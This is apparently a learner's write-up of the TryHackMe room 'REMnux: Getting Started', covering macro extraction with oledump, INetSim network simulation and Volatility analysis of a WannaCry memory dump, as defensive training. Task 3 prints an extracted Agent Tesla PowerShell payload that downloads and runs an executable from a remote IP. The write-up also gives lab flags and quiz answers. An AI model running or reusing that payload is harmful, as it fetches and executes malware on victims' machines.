<!-- viz:banner -->
<p align="center">
  <img src="../../../../../assets/banners/tryhackme-modules-cyber-security-101-12-defensive-security-tooling-03-remnux-getting-started.svg" alt="REMnux: Getting Started banner" width="100%">
</p>
<!-- /viz:banner -->

# TryHackMe Room: REMnux: Getting Started

**Path:** Defensive Security Tooling
**Module Type:** Malware Analysis + DFIR Environment
**Difficulty:** Beginner–Intermediate
**Status:** Completed

<!-- viz:icons -->
<p align="center">
  <a href="https://tryhackme.com/room/remnuxgettingstarted"><img src="https://cdn-images.tryhackme.com/room-icons/1773339707192-remnuxgettingstarted.png" width="110" alt="REMnux: Getting Started room icon"></a>
</p>
<p align="center">
  <a href="https://tryhackme.com/room/remnuxgettingstarted"><img src="https://img.shields.io/badge/TryHackMe-Open%20room-c11111?style=for-the-badge" alt="TryHackMe: Open room"></a>
  <img src="https://img.shields.io/badge/Difficulty-Easy-2ea44f?style=for-the-badge" alt="Difficulty: Easy">
</p>
<!-- /viz:icons -->

---

# Summary

This room introduces **REMnux**, a specialized Linux distro for malware analysis and DFIR.

It covers:

* Static analysis of malicious documents
* Macro + PowerShell payload analysis
* Fake network simulation using INetSim
* Memory forensics preprocessing using Volatility
* Evidence preprocessing workflows

---

# Rooms in This Module

| Order | Section       | Primary Focus        | Status |
| ----- | ------------- | -------------------- | ------ |
| 1     | Intro         | REMnux overview      | ✔      |
| 2     | Access        | VM usage             | ✔      |
| 3     | File Analysis | OLE + macros         | ✔      |
| 4     | Fake Network  | INetSim              | ✔      |
| 5     | Memory        | Volatility + strings | ✔      |
| 6     | Conclusion    | Wrap-up              | ✔      |

---

# Key Concepts Covered

* OLE document analysis
* VBA macro extraction
* PowerShell payload analysis
* Fake network simulation
* Memory forensics preprocessing
* DFIR evidence preparation

---

<!-- viz:diagram -->
# At a Glance

```mermaid
flowchart TD
    n0("Suspicious sample")
    n1("REMnux toolkit")
    n2("Static file inspection")
    n3("Network simulation")
    n4("Memory analysis")
    n0 --> n1
    n1 --> n2
    n2 --> n3
    n3 --> n4
    classDef c0 fill:#8250df,stroke:#4c2889,stroke-width:2px,color:#ffffff
    classDef c1 fill:#1f6feb,stroke:#0b3d91,stroke-width:2px,color:#ffffff
    classDef c2 fill:#0e8a8a,stroke:#075e5e,stroke-width:2px,color:#ffffff
    classDef c3 fill:#2ea44f,stroke:#165c2b,stroke-width:2px,color:#ffffff
    classDef c4 fill:#bf8700,stroke:#7d5800,stroke-width:2px,color:#ffffff
    classDef c5 fill:#d1242f,stroke:#82071e,stroke-width:2px,color:#ffffff
    class n0 c0
    class n1 c1
    class n2 c2
    class n3 c4
    class n4 c5
```

```mermaid
%%{init: {"theme": "base", "themeVariables": {"git0": "#111827", "gitBranchLabel0": "#ffffff", "cScale0": "#6d28d9", "cScaleLabel0": "#ffffff", "cScaleInv0": "#6d28d9", "cScale1": "#1d4ed8", "cScaleLabel1": "#ffffff", "cScaleInv1": "#1d4ed8", "cScale2": "#0f766e", "cScaleLabel2": "#ffffff", "cScaleInv2": "#0f766e", "cScale3": "#15803d", "cScaleLabel3": "#ffffff", "cScaleInv3": "#15803d", "cScale4": "#a16207", "cScaleLabel4": "#ffffff", "cScaleInv4": "#a16207", "cScale5": "#c2410c", "cScaleLabel5": "#ffffff", "cScaleInv5": "#c2410c", "cScale6": "#b91c1c", "cScaleLabel6": "#ffffff", "cScaleInv6": "#b91c1c", "cScale7": "#be185d", "cScaleLabel7": "#ffffff", "cScaleInv7": "#be185d", "cScale8": "#7e22ce", "cScaleLabel8": "#ffffff", "cScaleInv8": "#7e22ce", "cScale9": "#4338ca", "cScaleLabel9": "#ffffff", "cScaleInv9": "#4338ca", "cScale10": "#0369a1", "cScaleLabel10": "#ffffff", "cScaleInv10": "#0369a1", "cScale11": "#4d7c0f", "cScaleLabel11": "#ffffff", "cScaleInv11": "#4d7c0f"}}}%%
mindmap
  root((REMnux Getting Started))
    Intro
      REMnux overview
    Access
      VM usage
    File Analysis
      OLE + macros
    Fake Network
      INetSim
    Memory
      Volatility + strings
    Conclusion
      Wrap-up
```

---
<!-- /viz:diagram -->

# Room Notes & Task Breakdown

---

## Task 1: Introduction

**Room Objective:**
Understand REMnux as a malware analysis environment.

---

### Key Learning

* REMnux = ready-to-use malware lab
* Safe environment for analysis

---

### Insight

> [!TIP]
> Always analyze malware in isolated environments

---

## Task 2: Machine Access

**Room Objective:**
Understand file structure and environment setup.

---

### Key Learning

* Files located in:

```
/home/ubuntu/Desktop/tasks/
```

---

### Insight

> [!TIP]
> Always know your working directory before analysis

---

## Task 3: File Analysis (OLE + Macros)

**Room Objective:**
Analyze malicious document and extract payload.

---

### Tool Used

* `oledump.py`

---

### Command

```bash
oledump.py agenttesla.xlsm
```

---

### Key Findings

* VBA macro detected
* Data streams identified
* Macro located in:

```
VBA/ThisWorkbook
```

---

### Extract Macro

```bash
oledump.py agenttesla.xlsm -s 4 --vbadecompress
```

---

### Extracted Payload

```powershell
powershell -WindowStyle hidden -executionpolicy bypass;
Invoke-WebRequest -Uri http://193.203.203.67/rt/Doc-3737122pdf.exe -OutFile $TempFile;
Start-Process $TempFile;
```

---

### Key Learning

* Macros = initial access vector
* PowerShell = execution mechanism

---

### Q2: Parameter that selects a data stream?

`-s`

> [!NOTE]
> **Explanation:**  
> `oledump.py -s` picks the stream.

### Q6: First value from scanning the Agent Tesla document?

`16`

> [!NOTE]
> **Explanation:**  
> Counted from the tool output.

### Q7: Second value from scanning the Agent Tesla document?

`8`

> [!NOTE]
> **Explanation:**  
> Read from the tool output.

---

### Insight

> [!TIP]
> Document → Macro → PowerShell → Payload → Execution

---

## Task 4: Fake Network (INetSim)

**Room Objective:**
Simulate malware network activity safely.

---

### Setup

```bash
sudo nano /etc/inetsim/inetsim.conf
```

---

### Configuration Change

```
dns_default_ip = MACHINE_IP
```

---

### Start INetSim

```bash
sudo inetsim
```

---

### Simulated Download

```bash
sudo wget https://MACHINE_IP/second_payload.zip --no-check-certificate
```

---

### Key Learning

* Malware often downloads second-stage payloads
* Logs provide critical forensic evidence

---

### Log Location

```
/var/log/inetsim/report/
```

---

### Q1: Flag from the downloaded `flag.txt`?

`Tryhackme{remnux_edition}`

> [!NOTE]
> **Explanation:**  
> Served by the fake network.

### Q2: HTTP method used to fetch the file?

`GET`

> [!NOTE]
> **Explanation:**  
> Shown in the INetSim report.

---

### Insight

> [!TIP]
> INetSim allows safe observation of malware behavior without real internet access

---

## Task 5: Memory Investigation (Volatility)

**Room Objective:**
Analyze memory dump for suspicious activity.

---

### Memory File

```
wcry.mem
```

---

### Key Commands

```bash
vol3 -f wcry.mem windows.pstree.PsTree
vol3 -f wcry.mem windows.pslist.PsList
vol3 -f wcry.mem windows.cmdline.CmdLine
vol3 -f wcry.mem windows.filescan.FileScan
vol3 -f wcry.mem windows.dlllist.DllList
vol3 -f wcry.mem windows.psscan.PsScan
vol3 -f wcry.mem windows.malfind.Malfind
```

---

### Key Learning

* Memory reveals hidden processes and artifacts
* Use multiple plugins for full visibility

---

### Bulk Processing

```bash
for plugin in windows.malfind.Malfind windows.psscan.PsScan windows.pstree.PsTree windows.pslist.PsList windows.cmdline.CmdLine windows.filescan.FileScan windows.dlllist.DllList; do vol3 -q -f wcry.mem $plugin > wcry.$plugin.txt; done
```

---

### Strings Extraction

```bash
strings wcry.mem > wcry.strings.ascii.txt
strings -e l wcry.mem > wcry.strings.unicode_little_endian.txt
strings -e b wcry.mem > wcry.strings.unicode_big_endian.txt
```

---

### Q4: First process with suspected injected code?

`csrss.exe`

> [!NOTE]
> **Explanation:**  
> Flagged by Malfind.

### Q5: Second process with suspected injected code?

`winlogon.exe`

> [!NOTE]
> **Explanation:**  
> Flagged by Malfind.

### Q6: Path of `@WanaDecryptor@.exe`?

`C:\Intel\ivecuqmanpnirkt615`

> [!NOTE]
> **Explanation:**  
> Shown by DllList.

---

### Insight

> [!TIP]
> Preprocessing speeds up real-world DFIR investigations

---

## Task 6: Conclusion

---

### Key Takeaways

* REMnux provides a complete DFIR lab
* Covers:

  * File analysis
  * Network simulation
  * Memory forensics

---

# Tools Used

* oledump.py
* CyberChef
* INetSim
* Volatility
* strings

---

# Reflection

This module builds a strong DFIR foundation:

* Malware analysis workflow
* Payload extraction
* Network simulation
* Memory investigation

---

### From a Blue Team / SOC POV

* Macro-based initial access detection
* PowerShell execution monitoring
* Suspicious outbound connections
* Memory artifact analysis
